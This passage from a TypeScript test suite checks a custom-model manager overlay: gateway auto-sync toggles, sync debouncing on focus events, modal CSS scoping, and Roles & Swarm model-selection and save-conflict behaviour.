    expect(status.classList.contains('agy-status')).toBe(true);
    expect(status.classList.contains('agy-error')).toBe(true);

    // Reject malformed browser number input (validity.badInput with empty string value)
    f.input('agy-model-id', 'valid-id');
    f.input('agy-api-key', 'test-key');
    const timeoutInput = f.input('agy-timeout', '');
    Object.defineProperty(timeoutInput, 'validity', { configurable: true, value: { badInput: true } });
    await f.click('Save model', card);
    expect(status.textContent).toContain('Timeout');
    expect(f.document.getElementById('agy-modal-card')).toBeTruthy();

    // Escape closes modal even when focus falls back to document.body after a control is disabled
    const firstInput = f.document.getElementById('agy-provider') as HTMLElement;
    firstInput.focus();
    f.document.body.focus();
    f.document.body.dispatchEvent(new f.dom.window.KeyboardEvent('keydown', { key: 'Escape', bubbles: true }));
    expect(f.document.getElementById('agy-modal-card')).toBeNull();

    // Modal Close button stays responsive even while an async fleet transaction holds fleetBusy
    let releaseBusySave!: () => void;
    const f2 = await fixture(undefined, [
      {
        ...model,
        name: 'models/google-pool',
        provider: 'google-cloudcode',
        apiFormat: 'google',
        apiUrl: 'https://daily-cloudcode-pa.googleapis.com',
        googleAccounts: [
          {
            id: 'acc-1',
            email: 'one@example.com',
            accessToken: '********',
            refreshToken: '********',
            enabled: true,
          },
        ],
      },
    ]);
    f2.handlers['storage:save-custom-model'] = () =>
      new Promise((resolve) => {
        releaseBusySave = () => resolve({ success: true });
      });
    const poolSection = f2.document.getElementById('agy-google-account-pool-section')!;
    await vi.waitFor(() => expect(poolSection.hidden).toBe(false));
    await f2.click('Edit label', poolSection);
    const busyCard = f2.document.getElementById('agy-modal-card')!;
    const saveLabelBtn = Array.from(busyCard.querySelectorAll<HTMLButtonElement>('button')).find(
      (b) => b.textContent === 'Save account label',
    )!;
    saveLabelBtn.click();
    await settle();
    const closeBtn = Array.from(busyCard.querySelectorAll<HTMLButtonElement>('button')).find(
      (b) => b.textContent === 'Close',
    )!;
    closeBtn.click();
    expect(f2.document.getElementById('agy-modal-card')).toBeNull();
    releaseBusySave?.();
    await settle();
  });
});

describe('gateway auto-sync UI and event hooks', () => {
  it('renders #agy-gateway-auto-sync, enables on first untouched import, preserves explicit false, and saves toggled value', async () => {
    let storedGateway: { url: string; token: string; dashboardUrl: string; autoSync?: boolean } = {
      url: 'https://gateway.example',
      token: '********',
      dashboardUrl: 'https://dashboard.example',
    };
    const f = await fixture();
    f.handlers['storage:get-gateway'] = () => ({ ...storedGateway });
    f.handlers['storage:save-gateway'] = (cfg) => {
      storedGateway = { ...storedGateway, ...(cfg as typeof storedGateway) };
      return { success: true };
    };
    f.handlers['storage:import-gateway-models'] = () => {
      if (storedGateway.autoSync === undefined) storedGateway.autoSync = true;
      return { success: true, count: 1 };
    };

    // Fresh connection: checkbox starts unchecked, untouched import omits autoSync on save and ticks after import
    await f.click('Remote gateway');
    const toggle1 = f.input('agy-gateway-auto-sync');
    expect(toggle1.type).toBe('checkbox');
    expect(toggle1.checked).toBe(false);
    await f.click('Import model aliases');
    expect(f.invoke).toHaveBeenCalledWith('storage:save-gateway', {
      url: 'https://gateway.example',
      token: '********',
      dashboardUrl: 'https://dashboard.example',
    });
    expect(toggle1.checked).toBe(true);
    await f.click('Close');

    // Reload with autoSync: true, toggle off and Save connection -> explicit false persists
    await f.click('Remote gateway');
    const toggle2 = f.input('agy-gateway-auto-sync');
    expect(toggle2.checked).toBe(true);
    toggle2.checked = false;
    toggle2.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await f.click('Save connection');
    expect(f.invoke).toHaveBeenCalledWith('storage:save-gateway', {
      url: 'https://gateway.example',
      token: '********',
      dashboardUrl: 'https://dashboard.example',
      autoSync: false,
    });
    await f.click('Close');

    // Explicit false stays false after manual Import model aliases
    await f.click('Remote gateway');
    const toggle3 = f.input('agy-gateway-auto-sync');
    expect(toggle3.checked).toBe(false);
    await f.click('Import model aliases');
    expect(toggle3.checked).toBe(false);
  });

  it('deduplicates burst focus + visibilitychange events, refreshes closed-settings picker cache, and shows #agy-apply-notice on synced change', async () => {
    let now = 1_700_000_000_000;
    const f = await fixture('<main id="workspace-root"></main>', [], undefined, ({ dom }) => {
      vi.spyOn((dom.window as unknown as { Date: DateConstructor }).Date, 'now').mockImplementation(() => now);
    });
    // Advance past startup sync cooldown before testing burst focus + visibilitychange
    now += 20_000;
    let resolveSync!: (value: unknown) => void;
    const syncSpy = vi.fn(
      () =>
        new Promise((resolve) => {
          resolveSync = resolve;
        }),
    );
    f.handlers['storage:sync-gateway-models'] = syncSpy;

    const getCallsBefore = f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length;
    f.dom.window.dispatchEvent(new f.dom.window.Event('focus'));
    f.dom.window.document.dispatchEvent(new f.dom.window.Event('visibilitychange'));
    await settle();

    expect(syncSpy).toHaveBeenCalledTimes(1);
    expect(syncSpy).toHaveBeenCalledWith({ minIntervalMs: 15000 });

    resolveSync({
      success: true,
      status: 'synced',
      added: 1,
      updated: 0,
      removed: 0,
      skippedCollisions: 0,
      count: 1,
      changed: true,
    });
    await settle();

    await vi.waitFor(() => {
      expect(f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length).toBeGreaterThan(
        getCallsBefore,
      );
    });
    // Cooldown skips immediate follow-up focus within 15s
    f.dom.window.dispatchEvent(new f.dom.window.Event('focus'));
    await settle();
    expect(syncSpy).toHaveBeenCalledTimes(1);

    // Mount Settings and confirm persistent #agy-apply-notice (new-session) becomes visible
    f.document.body.insertAdjacentHTML('beforeend', '<section id="settings"><h2>Models &amp; Usage</h2></section>');
    await vi.waitFor(() => {
      const notice = f.document.getElementById('agy-apply-notice');
      expect(notice).not.toBeNull();
      expect(notice?.hidden).toBe(false);
    });
    const notice = f.document.getElementById('agy-apply-notice');
    expect(notice?.dataset.scope).toBe('new-session');
    expect(notice?.textContent).toContain('+1 added');
  });

  it('fails soft with no #agy-apply-notice on unchanged, offline, undefined, or rejected gateway auto-sync responses', async () => {
    let now = 1_700_000_100_000;
    for (const outcome of [
      () => ({
        success: true,
        status: 'unchanged',
        added: 0,
        updated: 0,
        removed: 0,
        skippedCollisions: 0,
        count: 1,
        changed: false,
        reason: 'not-modified',
      }),
      () => ({
        success: true,
        status: 'offline',
        added: 0,
        updated: 0,
        removed: 0,
        skippedCollisions: 0,
        count: 0,
        changed: false,
        reason: 'error',
        error: 'ECONNREFUSED',
      }),
      () => undefined,
      () => Promise.reject(new Error('IPC failure')),
    ]) {
      const f = await fixture(undefined, undefined, undefined, ({ dom }) => {
        vi.spyOn((dom.window as unknown as { Date: DateConstructor }).Date, 'now').mockImplementation(() => now);
      });
      now += 20_000;
      const syncSpy = vi.fn(outcome);
      f.handlers['storage:sync-gateway-models'] = syncSpy;
      const getCallsBefore = f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length;
      f.dom.window.dispatchEvent(new f.dom.window.Event('focus'));
      await settle();
      expect(syncSpy).toHaveBeenCalledTimes(1);
      expect(f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length).toBe(getCallsBefore);
      const notice = f.document.getElementById('agy-apply-notice');
      expect(!notice || notice.hidden).toBe(true);
      f.dom.window.dispatchEvent(new f.dom.window.Event('pagehide'));
    }
  });

  it('detaches window focus listener on pagehide so later focus events do not invoke storage:sync-gateway-models', async () => {
    let now = 1_700_000_200_000;
    const f = await fixture(undefined, undefined, undefined, ({ dom }) => {
      vi.spyOn((dom.window as unknown as { Date: DateConstructor }).Date, 'now').mockImplementation(() => now);
    });
    const callsBefore = f.invoke.mock.calls.filter(([ch]) => ch === 'storage:sync-gateway-models').length;
    f.dom.window.dispatchEvent(new f.dom.window.Event('pagehide'));
    now += 20_000;
    f.dom.window.dispatchEvent(new f.dom.window.Event('focus'));
    await settle();
    expect(f.invoke.mock.calls.filter(([ch]) => ch === 'storage:sync-gateway-models').length).toBe(callsBefore);
  });

  it('aborts post-pagehide DOM/cache updates when an in-flight sync resolves after pagehide', async () => {
    let now = 1_700_000_300_000;
    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2></section>',
      [],
      undefined,
      ({ dom }) => {
        vi.spyOn((dom.window as unknown as { Date: DateConstructor }).Date, 'now').mockImplementation(() => now);
      },
    );
    now += 20_000;
    let resolveSync!: (value: unknown) => void;
    f.handlers['storage:sync-gateway-models'] = () =>
      new Promise((resolve) => {
        resolveSync = resolve;
      });
    const getCallsBefore = f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length;

    f.dom.window.dispatchEvent(new f.dom.window.Event('focus'));
    await settle();
    f.dom.window.dispatchEvent(new f.dom.window.Event('pagehide'));

    resolveSync({
      success: true,
      status: 'synced',
      added: 1,
      updated: 0,
      removed: 0,
      skippedCollisions: 0,
      count: 1,
      changed: true,
    });
    await settle();

    expect(f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length).toBe(getCallsBefore);
    const notice = f.document.getElementById('agy-apply-notice');
    expect(!notice || notice.hidden).toBe(true);
  });

  it('does not update modal status when storage:get-gateway rejects after the Remote gateway modal is closed', async () => {
    let rejectGateway!: (reason?: unknown) => void;
    const f = await fixture();
    f.handlers['storage:get-gateway'] = () =>
      new Promise((_resolve, reject) => {
        rejectGateway = reject;
      });

    void f.click('Remote gateway');
    await settle();
    const statusEl = f.document.querySelector<HTMLElement>('#agy-modal-card .agy-modal-status')!;
    expect(statusEl).toBeTruthy();

    await f.click('Close');
    expect(statusEl.isConnected).toBe(false);

    rejectGateway(new Error('Gateway IPC closed after unmount'));
    await settle();

    expect(statusEl.textContent).toBe('');
  });

  it('does not leak modal sizing CSS onto native .agy-dialog elements while still styling primary and stacked CustGrav modals', async () => {
    const f = await fixture();
    const css = f.document.getElementById('agy-manager-style')?.textContent || '';
    expect(css).not.toContain(',.agy-dialog)');
    expect(css).not.toMatch(/(^|[}\s,])\.agy-dialog(?![a-zA-Z0-9_-])/);

    const nativeDialog = f.document.createElement('div');
    nativeDialog.className = 'agy-dialog';
    nativeDialog.setAttribute('role', 'dialog');
    f.document.body.append(nativeDialog);

    expect(f.dom.window.getComputedStyle(nativeDialog).width).not.toBe('680px');
    for (const size of ['sm', 'lg'] as const) {
      nativeDialog.dataset.size = size;
      expect(f.dom.window.getComputedStyle(nativeDialog).width).not.toBe(size === 'sm' ? '480px' : '760px');
    }
    delete nativeDialog.dataset.size;

    const strippedCss = css.replace(/@keyframes\s+[^{]+\{(?:[^{}]|\{[^}]*\})*\}/g, '').replace(/@media[^{]+\{/g, '');
    for (const block of strippedCss.split('}')) {
      const braceIdx = block.indexOf('{');
      if (braceIdx < 0) continue;
      const selector = block.slice(0, braceIdx).trim();
      if (!selector || selector.includes('::')) continue;
      try {
        expect(nativeDialog.matches(selector), `Selector "${selector}" leaked onto native .agy-dialog`).toBe(false);
      } catch {
        // Ignore selectors unsupported by JSDOM's selector engine
      }
    }

    await f.click('Add model');
    const modalCard = f.document.getElementById('agy-modal-card')!;
    expect(modalCard.classList.contains('agy-modal-card')).toBe(true);
    expect(modalCard.classList.contains('agy-dialog')).toBe(true);
    expect(modalCard.dataset.size).toBe('lg');
    expect(f.dom.window.getComputedStyle(modalCard).width).toBe('760px');

    const stackedOverlay = f.document.createElement('div');
    stackedOverlay.className = 'agy-modal-overlay agy-modal-stacked';
    const stackedCard = f.document.createElement('div');
    stackedCard.className = 'agy-modal-card agy-dialog';
    stackedCard.dataset.size = 'sm';
    stackedOverlay.append(stackedCard);
    f.document.body.append(stackedOverlay);
    expect(f.dom.window.getComputedStyle(stackedCard).width).toBe('480px');
  });

  it('shows #agy-byok-notice inside #agy-custom-models-section only when native api-keys status badge is Active', async () => {
    const activeDialog = await fixture(
      '<div role="dialog" aria-label="Settings">' +
        '<section id="settings"><h2>Models &amp; Usage</h2></section>' +
        '<section data-testid="api-keys-section"><span data-testid="api-keys-status-badge">Active</span></section>' +
        '</div>',
      [model],
      'http://127.0.0.1:54321/c/chat',
    );
    const activeNotice = activeDialog.document.querySelector<HTMLElement>(
      '#agy-custom-models-section #agy-byok-notice',
    );
    expect(activeNotice).toBeTruthy();
    expect(activeNotice?.hidden).toBe(false);
    expect(activeNotice?.textContent).toMatch(/generativelanguage\.googleapis\.com/i);

    // Toggling the native badge to Inactive hides #agy-byok-notice dynamically
    const badge = activeDialog.document.querySelector<HTMLElement>(
      '[data-testid="api-keys-section"] [data-testid="api-keys-status-badge"]',
    );
    expect(badge).toBeTruthy();
    if (!badge) throw new Error('Expected api-keys-status-badge');
    badge.textContent = 'Inactive — Relaunch to apply';
    await vi.waitFor(() => {
      expect(activeNotice?.hidden).toBe(true);
    });

    const inactiveDialog = await fixture(
      '<div role="dialog" aria-label="Settings">' +
        '<section id="settings"><h2>Models &amp; Usage</h2></section>' +
        '<section data-testid="api-keys-section"><span data-testid="api-keys-status-badge">Inactive — Relaunch to apply</span></section>' +
        '</div>',
      [model],
      'http://127.0.0.1:54321/c/chat',
    );
    const inactiveNotice = inactiveDialog.document.querySelector<HTMLElement>(
      '#agy-custom-models-section #agy-byok-notice',
    );
    expect(inactiveNotice).toBeTruthy();
    expect(inactiveNotice?.hidden).toBe(true);
  });
});

describe('overlay roles/swarm parity', () => {
  it('toggles off, selected and all without silently truncating enabled models', async () => {
    const { getSwarmSuggestedMode, isModelInSwarm, computeNextSwarmConfigForToggle } =
      await import('../src/overlay/roles-swarm-modal');
    const base = {
      schemaVersion: 1,
      fallbackSynthesis: 'auto',
      mode: 'merge',
      customPlacement: 'append',
      filterByUpstreamCatalog: true,
      roleIdMode: 'exact',
    } as const;
    const models = Array.from({ length: 65 }, (_, i) => ({ ...model, name: `models/${i}` }));
    expect(getSwarmSuggestedMode(base)).toBe('off');
    const selected = computeNextSwarmConfigForToggle(base, models, 'models/0');
    expect(selected.swarmSuggestedModels).toEqual(['models/0']);
    expect(isModelInSwarm(models[0], selected)).toBe(true);
    expect(isModelInSwarm({ ...models[0], enabled: false }, selected)).toBe(false);
    expect(getSwarmSuggestedMode(computeNextSwarmConfigForToggle(selected, models, 'models/0'))).toBe('off');
    const all = { ...base, includeCustomInSwarmSuggestedModels: true };
    expect(() => computeNextSwarmConfigForToggle(all, models, 'models/0')).toThrow(/64/);
    expect(computeNextSwarmConfigForToggle(all, models.slice(0, 64), 'models/0').swarmSuggestedModels).toHaveLength(63);
  });
});

describe('overlay preview parity', () => {
  it('rejects ambiguous remaining names when leaving all mode', async () => {
    const { computeNextSwarmConfigForToggle } = await import('../src/overlay/roles-swarm-modal');
    const all = {
      schemaVersion: 1,
      fallbackSynthesis: 'auto',
      mode: 'merge',
      customPlacement: 'append',
      filterByUpstreamCatalog: true,
      roleIdMode: 'exact',
      includeCustomInSwarmSuggestedModels: true,
    } as const;
    for (const duplicate of [model, { ...model, enabled: false }]) {
      expect(() =>
        computeNextSwarmConfigForToggle(all, [model, duplicate, { ...model, name: 'models/beta' }], 'models/beta'),
      ).toThrow(/duplicate|ambiguous/i);
    }
  });

  it('uses verified identities and preserves unknowns in local preview', async () => {
    const { computeOverlayEffectiveRoles, computeOverlayEffectiveSwarm } =
      await import('../src/overlay/roles-swarm-modal');
    const base = {
      schemaVersion: 1,
      fallbackSynthesis: 'auto',
      mode: 'replace',
      customPlacement: 'append',
      filterByUpstreamCatalog: true,
      roleIdMode: 'both',
      includeCustomInSwarmSuggestedModels: true,
    } as const;
    const models = [
      {
        ...model,
        name: 'models/a',
        nativeModelId: 'MODEL_A',
        nativeCatalogId: 'custom-foo-low',
        nativeRoles: ['executor'] as 'executor'[],
      },
      {
        ...model,
        name: 'models/b',
        nativeModelId: 'MODEL_B',
        nativeCatalogId: 'custom-foo-high',
        nativeRoles: ['orchestrator'] as 'orchestrator'[],
      },
      { ...model, name: 'models/unknown', nativeRoles: ['executor'] as 'executor'[] },
    ];
    expect(computeOverlayEffectiveRoles(models, base)).toEqual({
      orchestrators: ['custom-foo-high', 'custom-foo'],
      executors: ['custom-foo-low', 'custom-foo'],
    });
    expect(computeOverlayEffectiveSwarm(models, base)).toMatchObject({
      mode: 'all',
      suggestedModels: ['models/a', 'models/b'],
      suggestedCatalogIds: ['custom-foo-low', 'custom-foo-high'],
      unavailableModels: ['models/unknown'],
    });
    expect(
      computeOverlayEffectiveSwarm(models, { ...base, swarmDefaultWorkerModel: 'models/unknown' }).defaultWorkerStatus,
    ).toBe('unavailable');
    expect(
      computeOverlayEffectiveSwarm([{ ...models[0], enabled: false }], { ...base, swarmDefaultWorkerModel: 'models/a' })
        .defaultWorkerStatus,
    ).toBe('disabled');
    expect(
      computeOverlayEffectiveSwarm([models[0], models[0]], { ...base, swarmDefaultWorkerModel: 'models/a' })
        .defaultWorkerStatus,
    ).toBe('missing');
  });
});

describe('overlay preview lookup corrections', () => {
  it('resolves verified alias tiers without skipping disabled or ambiguous matches', async () => {
    const { computeOverlayEffectiveSwarm } = await import('../src/overlay/roles-swarm-modal');
    const base = {
      schemaVersion: 1,
      fallbackSynthesis: 'auto',
      mode: 'merge',
      customPlacement: 'append',
      filterByUpstreamCatalog: true,
      roleIdMode: 'exact',
      swarmDefaultWorkerModel: 'a',
    } as const;
    const active = { ...model, name: 'models/a', nativeModelId: 'ID_A', nativeCatalogId: 'custom-a' };
    expect(computeOverlayEffectiveSwarm([active], base)).toMatchObject({
      defaultWorkerStatus: 'active',
      defaultWorkerResolvedName: 'models/a',
    });
    expect(
      computeOverlayEffectiveSwarm(
        [
          { ...active, enabled: false },
          { ...active, name: 'models/other', nativeCatalogId: 'other', displayName: 'custom-a' },
        ],
        { ...base, swarmDefaultWorkerModel: 'custom-a' },
      ).defaultWorkerStatus,
    ).toBe('disabled');
    expect(computeOverlayEffectiveSwarm([active, active], base).defaultWorkerStatus).toBe('missing');
  });

  it('chooses first enabled occurrence in all mode', async () => {
    const { computeOverlayEffectiveSwarm } = await import('../src/overlay/roles-swarm-modal');
    const base = {
      schemaVersion: 1,
      fallbackSynthesis: 'auto',
      mode: 'merge',
      customPlacement: 'append',
      filterByUpstreamCatalog: true,
      roleIdMode: 'exact',
      includeCustomInSwarmSuggestedModels: true,
    } as const;
    const active = { ...model, nativeModelId: 'ID_A', nativeCatalogId: 'custom-a' };
    expect(computeOverlayEffectiveSwarm([{ ...active, enabled: false }, active], base)).toMatchObject({
      suggestedModels: [model.name],
      suggestedCatalogIds: ['custom-a'],
      unavailableModels: [],
    });
  });
});

describe('overlay preview strict alias priority', () => {
  it('does not match empty aliases and retains incomplete catalog identities ahead of display aliases', async () => {
    const { computeOverlayEffectiveSwarm } = await import('../src/overlay/roles-swarm-modal');
    const base = {
      schemaVersion: 1,
      fallbackSynthesis: 'auto',
      mode: 'merge',
      customPlacement: 'append',
      filterByUpstreamCatalog: true,
      roleIdMode: 'exact',
    } as const;
    const incomplete = { ...model, name: 'models/a', nativeCatalogId: 'custom-a', externalModelName: 'x/' };
    const display = {
      ...model,
      name: 'models/b',
      displayName: 'custom-a',
      nativeCatalogId: 'custom-b',
      nativeModelId: 'ID_B',
    };
    expect(
      computeOverlayEffectiveSwarm([incomplete, display], { ...base, swarmDefaultWorkerModel: 'custom-a' }),
    ).toMatchObject({ defaultWorkerStatus: 'unavailable', defaultWorkerResolvedName: 'models/a' });
    expect(
      computeOverlayEffectiveSwarm([incomplete, { ...display, displayName: '' }], {
        ...base,
        swarmDefaultWorkerModel: 'models/',
      }).defaultWorkerStatus,
    ).toBe('missing');
  });
});

describe('Roles & Swarm 4-tab modal workflows and concurrency', () => {
  const revA = 'a'.repeat(64);
  const revB = 'b'.repeat(64);
  const baseDefaults = {
    schemaVersion: 1,
    fallbackSynthesis: 'auto',
    mode: 'merge',
    customPlacement: 'append',
    filterByUpstreamCatalog: true,
    roleIdMode: 'exact',
  } as const;

  function makeSavedModels(count: number) {
    return Array.from({ length: count }, (_, index) => ({
      ...model,
      name: `models/m-${index}`,
      displayName: `Model ${index}`,
      externalModelName: `ext-${index}`,
      nativeModelId: `NATIVE_${index}`,
      nativeCatalogId: `custom-m-${index}`,
      nativePickerAvailable: true,
    }));
  }

  it('enforces 65-model cap without truncation, normalizes empty Selected -> Off, supports keyboard radiogroup and clears default worker', async () => {
    const models65 = makeSavedModels(65);
    const f = await fixture(undefined, [
      ...models65,
      {
        ...model,
        name: 'models/disabled-one',
        displayName: 'Disabled One',
        enabled: false,
      },
    ]);
    let config: Record<string, unknown> = {
      ...baseDefaults,
      includeCustomInSwarmSuggestedModels: true,
      swarmDefaultWorkerModel: 'a-alias',
    };
    const savedPayloads: { cfg: unknown; expectedRevision?: unknown }[] = [];
    f.handlers['storage:get-orchestrator-roles-config'] = () => ({
      config,
      defaults: baseDefaults,
      effectiveRoles: { orchestrators: [], executors: [] },
      effectiveSwarm: {
        mode: 'all',
        defaultWorkerModel: 'a-alias',
        defaultWorkerStatus: 'missing',
        suggestedModels: models65.map((m) => m.name),
        suggestedCatalogIds: models65.map((m) => m.nativeCatalogId),
        unavailableModels: [],
      },
      configSource: 'file',
      revision: revA,
    });
    f.handlers['storage:save-orchestrator-roles-config'] = (next, expectedRevision) => {
      savedPayloads.push({ cfg: next, expectedRevision });
      config = next as Record<string, unknown>;
      return {
        success: true,
        config,
        defaults: baseDefaults,
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'file',
        revision: revB,
      };
    };

    await f.click('Roles & Swarm');
    const modal = f.document.getElementById('agy-modal-card')!;
    const modeGroup = f.document.getElementById('agy-orch-swarm-mode')!;
    const offRadio = modeGroup.querySelector<HTMLButtonElement>('[data-swarm-mode="off"]')!;
    const selectedRadio = modeGroup.querySelector<HTMLButtonElement>('[data-swarm-mode="selected"]')!;
    const allRadio = modeGroup.querySelector<HTMLButtonElement>('[data-swarm-mode="all"]')!;
    const defaultSelect = f.document.getElementById('agy-orch-swarm-default-model') as HTMLSelectElement;

    // Preserves saved alias selector until explicitly cleared
    expect(defaultSelect.value).toBe('a-alias');
    f.document.getElementById('agy-orch-swarm-default-clear')!.click();
    await settle();
    expect(defaultSelect.value).toBe('');

    // Switching All enabled -> Selected models with 65 enabled models fails loudly and stays on All enabled
    await f.click('Selected models', modeGroup);
    expect(allRadio.getAttribute('aria-checked')).toBe('true');
    expect(selectedRadio.getAttribute('aria-checked')).toBe('false');
    expect(modal.querySelector('.agy-modal-status')?.textContent).toMatch(/64/);

    // Same failure when clicking a model's Swarm button inside Models tab under >64 enabled models
    const firstRowSwarmBtn = f.document.querySelector<HTMLButtonElement>(
      '#agy-roles-models-list [data-model-name="models/m-0"] button[data-role-action="swarm"]',
    )!;
    firstRowSwarmBtn.click();
    await settle();
    expect(allRadio.getAttribute('aria-checked')).toBe('true');
    expect(modal.querySelector('.agy-modal-status')?.textContent).toMatch(/64/);

    // Switch via keyboard End/ArrowLeft/Home on radiogroup: All enabled -> Off (0) -> Selected (empty)
    allRadio.focus();
    allRadio.dispatchEvent(new f.dom.window.KeyboardEvent('keydown', { key: 'Home', bubbles: true }));
    await settle();
    expect(offRadio.getAttribute('aria-checked')).toBe('true');
    expect(offRadio.tabIndex).toBe(0);
    expect(allRadio.tabIndex).toBe(-1);

    offRadio.dispatchEvent(new f.dom.window.KeyboardEvent('keydown', { key: 'ArrowRight', bubbles: true }));
    await settle();
    expect(selectedRadio.getAttribute('aria-checked')).toBe('true');
    expect(selectedRadio.tabIndex).toBe(0);

    // Empty Selected hint is visible and saving normalizes empty Selected -> Off
    expect(f.document.getElementById('agy-orch-swarm-chips')?.textContent).toMatch(/Off/i);
    await f.click('Save', modal);
    expect(savedPayloads).toHaveLength(1);
    expect(savedPayloads[0].expectedRevision).toBe(revA);
    expect(savedPayloads[0].cfg).not.toHaveProperty('includeCustomInSwarmSuggestedModels');
    expect(savedPayloads[0].cfg).not.toHaveProperty('swarmSuggestedModels');
    await f.click('Close', modal);
  });

  it('allows 64-model All -> Selected materialization without truncation and removes stale chips', async () => {
    const models64 = makeSavedModels(64);
    const f64 = await fixture(undefined, models64);
    let cfg64: Record<string, unknown> = {
      ...baseDefaults,
      includeCustomInSwarmSuggestedModels: true,
      swarmSuggestedModels: ['models/m-0', 'models/stale-missing'],
    };
    f64.handlers['storage:get-orchestrator-roles-config'] = () => ({
      config: cfg64,
      defaults: baseDefaults,
      effectiveRoles: { orchestrators: [], executors: [] },
      configSource: 'file',
      revision: revA,
    });
    f64.handlers['storage:save-orchestrator-roles-config'] = (next) => {
      cfg64 = next as Record<string, unknown>;
      return {
        success: true,
        config: cfg64,
        defaults: baseDefaults,
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'file',
        revision: revB,
      };
    };
    await f64.click('Roles & Swarm');
    const chips = f64.document.getElementById('agy-orch-swarm-chips')!;
    expect(chips.textContent).toContain('models/stale-missing');
    const removeStaleBtn = chips.querySelector<HTMLButtonElement>('[data-remove-swarm="models/stale-missing"]')!;
    removeStaleBtn.click();
    await settle();
    expect(chips.textContent).not.toContain('models/stale-missing');
    await f64.click('All enabled', f64.document.getElementById('agy-orch-swarm-mode')!);
    await f64.click('Selected models', f64.document.getElementById('agy-orch-swarm-mode')!);
    expect(f64.document.querySelectorAll('#agy-orch-swarm-chips [data-remove-swarm]').length).toBe(64);
    await f64.click('Save', f64.document.getElementById('agy-modal-card')!);
    expect((cfg64.swarmSuggestedModels as string[]).length).toBe(64);
    await f64.click('Close');
  });

  it('prevents ambiguous duplicate materialization when transitioning All -> Selected', async () => {
    const dupModels = [
      {
        ...model,
        name: 'models/dup',
        displayName: 'Dup 1',
        nativeModelId: 'D1',
        nativeCatalogId: 'c1',
        nativePickerAvailable: true,
      },
      { ...model, name: 'models/dup', displayName: 'Dup 2', enabled: false },
      {
        ...model,
        name: 'models/unique',
        displayName: 'Unique',
        nativeModelId: 'U1',
        nativeCatalogId: 'c2',
        nativePickerAvailable: true,
      },
    ];
    const fDup = await fixture(undefined, dupModels);
    fDup.handlers['storage:get-orchestrator-roles-config'] = () => ({
      config: { ...baseDefaults, includeCustomInSwarmSuggestedModels: true },
      defaults: baseDefaults,
      effectiveRoles: { orchestrators: [], executors: [] },
      configSource: 'file',
      revision: revA,
    });
    await fDup.click('Roles & Swarm');
    await fDup.click('Selected models', fDup.document.getElementById('agy-orch-swarm-mode')!);
    expect(
      fDup.document.querySelector('#agy-orch-swarm-mode [data-swarm-mode="all"]')?.getAttribute('aria-checked'),
    ).toBe('true');
    expect(fDup.document.getElementById('agy-modal-card')?.querySelector('.agy-modal-status')?.textContent).toMatch(
      /duplicate|ambiguous/i,
    );
  });

  it('orders guarded set-native-roles before saveOrchestratorRolesConfig, handles partial save baseline and close, blocks unstarted writes after close, and reports conflicts with or without status', async () => {
    const models = [
      {
        ...model,
        name: 'models/a',
        displayName: 'Alpha',
        nativeModelId: 'A1',
        nativeCatalogId: 'custom-a',
        nativePickerAvailable: true,
        nativeRoles: ['orchestrator'],
      },
      {
        ...model,
        name: 'models/b',
        displayName: 'Beta',
        nativeModelId: 'B1',
        nativeCatalogId: 'custom-b',
        nativePickerAvailable: true,
      },
    ];
    const callOrder: string[] = [];
    let roleBReject = true;
    let roleCallCount = 0;
    const f = await fixture(undefined, models);
    f.handlers['storage:get-orchestrator-roles-config'] = () => ({
      config: { ...baseDefaults },
      defaults: baseDefaults,
      effectiveRoles: { orchestrators: ['custom-a'], executors: [] },
      configSource: 'file',
      revision: revA,
    });
    f.handlers['storage:save-custom-model'] = (payload) => {
      const req = payload as { action?: string; name?: string; expectedNativeRoles?: string[]; nativeRoles?: string[] };
      if (req.action === 'set-native-roles') {
        roleCallCount++;
        callOrder.push(
          `role:${req.name}:${JSON.stringify(req.expectedNativeRoles)}->${JSON.stringify(req.nativeRoles)}`,
        );
        if (req.name === 'models/b' && roleBReject) {
          // Simulate loopback-style resolved error WITHOUT numeric .status
          return { success: false, error: 'Saved model or its native roles changed. Reload and try again.' };
        }
        const entry = models.find((m) => m.name === req.name);
        if (entry) {
          if (req.nativeRoles && req.nativeRoles.length > 0) entry.nativeRoles = [...req.nativeRoles];
          else delete (entry as Record<string, unknown>).nativeRoles;
        }
        return { success: true };
      }
      return { success: true };
    };
    f.handlers['storage:save-orchestrator-roles-config'] = (cfg, expectedRevision) => {
      callOrder.push(`config:${String(expectedRevision)}`);
      return {
        success: true,
        config: cfg,
        defaults: baseDefaults,
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'file',
        revision: revB,
      };
    };
    f.handlers['storage:reset-orchestrator-roles-config'] = () => {
      const err = Object.assign(new Error('Roles & Swarm configuration changed. Reload and try again.'), {
        status: 409,
      });
      throw err;
    };

    const mount = f.document.getElementById('settings')!;
    let refreshCount = 0;
    const refreshBtn = f.document.createElement('button');
    refreshBtn.textContent = 'Refresh';
    refreshBtn.addEventListener('click', () => {
      refreshCount++;
    });
    mount.append(refreshBtn);

    await f.click('Roles & Swarm');
    const modal = f.document.getElementById('agy-modal-card')!;
    // Toggle Alpha off orchestrator and Beta on executor
    const alphaOrch = modal.querySelector<HTMLButtonElement>(
      '[data-model-name="models/a"] button[data-role-action="orchestrator"]',
    )!;
    const betaExec = modal.querySelector<HTMLButtonElement>(
      '[data-model-name="models/b"] button[data-role-action="executor"]',
    )!;
    alphaOrch.click();
    betaExec.click();
    await settle();

    // Save: Alpha succeeds, Beta resolves { success: false, error } without .status -> config save NOT attempted, refresh + restart notice still fire
    await f.click('Save', modal);
    expect(callOrder).toEqual(['role:models/a:["orchestrator"]->[]', 'role:models/b:[]->["executor"]']);
    expect(modal.querySelector('.agy-modal-status')?.textContent).toContain(
      'Saved model or its native roles changed. Reload and try again.',
    );
    expect(f.document.getElementById('agy-apply-notice')?.dataset.scope).toBe('restart-required');
    expect(refreshCount).toBeGreaterThan(0);

